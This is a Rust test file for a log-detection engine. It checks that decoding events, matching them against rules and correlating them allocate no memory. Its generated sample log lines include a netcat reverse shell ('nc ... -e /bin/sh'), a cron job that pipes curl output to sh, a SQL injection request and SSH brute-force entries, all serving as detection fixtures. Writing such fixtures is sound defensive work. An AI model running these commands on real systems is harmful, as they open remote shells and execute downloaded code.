// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.
// SPDX-License-Identifier: MIT

//! Once warm, naming an event's fields, matching it against every rule and
//! counting it in every correlation allocate nothing. Counted with a global
//! allocator, which is the only unsafe code in this crate and exists only
//! in this test.

#![allow(unsafe_code, missing_docs, clippy::unwrap_used)]

use std::alloc::{GlobalAlloc, Layout, System};
use std::cell::Cell;

use wardeon_core::{Event, Limits, ecs};
use wardeon_detect::correlate::EventRef;
use wardeon_detect::decode::decode;
use wardeon_detect::engine::Scratch;
use wardeon_detect::ruleset::Ruleset;

struct Counting;

thread_local! {
    static ALLOCS: Cell<u64> = const { Cell::new(0) };
    static ON: Cell<bool> = const { Cell::new(false) };
}

fn count() {
    if ON.get() {
        ALLOCS.set(ALLOCS.get() + 1);
    }
}

unsafe impl GlobalAlloc for Counting {
    unsafe fn alloc(&self, l: Layout) -> *mut u8 {
        count();
        unsafe { System.alloc(l) }
    }
    unsafe fn dealloc(&self, p: *mut u8, l: Layout) {
        unsafe { System.dealloc(p, l) }
    }
    unsafe fn realloc(&self, p: *mut u8, l: Layout, n: usize) -> *mut u8 {
        count();
        unsafe { System.realloc(p, l, n) }
    }
}

#[global_allocator]
static A: Counting = Counting;

/// Lines of every kind the decoders and the built-in rules know, attacks
/// among them, with a number that changes from round to round.
fn line(e: &mut Event, kind: usize, i: usize, text: &mut String) {
    use std::fmt::Write;
    text.clear();
    let ip = i % 200;
    let n = i % 60_000;
    let _ = match kind {
        0 => write!(
            text,
            "Dec 29 12:00:01 web-1 sshd[{n}]: Failed password for invalid user u{n} from 10.1.0.{ip} port {n} ssh2"
        ),
        1 => write!(
            text,
            "2026-12-29T12:00:01.5+07:00 web-1 sshd[{n}]: Accepted password for root from 10.1.0.{ip} port {n} ssh2"
        ),
        2 => write!(
            text,
            "10.1.0.{ip} - - [29/Dec/2026:12:00:01 +0700] \"GET /p{n}?id=1%20union%20select%20{n} HTTP/1.1\" 404 {n} \"-\" \"sqlmap/1\""
        ),
        3 => write!(
            text,
            "Dec 29 12:00:01 web-1 sudo: u{n} : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/nc 10.1.0.{ip} {n} -e /bin/sh"
        ),
        4 => write!(
            text,
            "Dec 29 12:00:01 web-1 CRON[{n}]: (root) CMD (curl http://10.1.0.{ip}/{n} | sh)"
        ),
        5 => write!(
            text,
            "Dec 29 12:00:01 web-1 kernel: nginx[{n}]: segfault at {n} ip 0 sp 0 error 4"
        ),
        _ => write!(text, "GET /health 200 in {n}ms from 10.1.0.{ip}"),
    };
    e.reset(
        i as i64 * 1_000_000_000,
        if kind == 6 { "app" } else { "file" },
    );
    e.set_message(text);
    e.push_field(ecs::HOST_NAME, "web-1");
}

#[test]
fn an_event_is_named_matched_and_counted_without_allocating() {
    let set = Ruleset::load(&wardeon_detect::builtin::sources().collect::<Vec<_>>());
    let (mut memory, mut scratch) = (set.memory(), Scratch::new());
    let mut e = Event::new(0, "", Limits::DEFAULT);
    let mut text = String::with_capacity(1024);
    let mut hits = Vec::with_capacity(64);
    let mut matched = 0u64;
    let mut run = |from: usize, to: usize| {
        let mut total = 0;
        for i in from..to {
            line(&mut e, i % 7, i, &mut text);
            ON.set(true);
            decode(&mut e);
            hits.clear();
            hits.extend_from_slice(set.matches(&e, &mut scratch));
            for &r in &hits {
                let at = EventRef {
                    time: e.time_unix_nanos(),
                    id: i as u64,
                };
                set.follow(r, &e, at, &mut memory, |_| matched += 1);
            }
            ON.set(false);
            total += ALLOCS.replace(0);
        }
        total
    };
    // The regular expressions build their automata as they meet new text,
    // so a few rounds pass before every kind of line has been seen.
    run(0, 70_000);
    assert_eq!(run(70_000, 140_000), 0);
    assert!(matched > 70_000, "the lines set nothing off: {matched}");
}
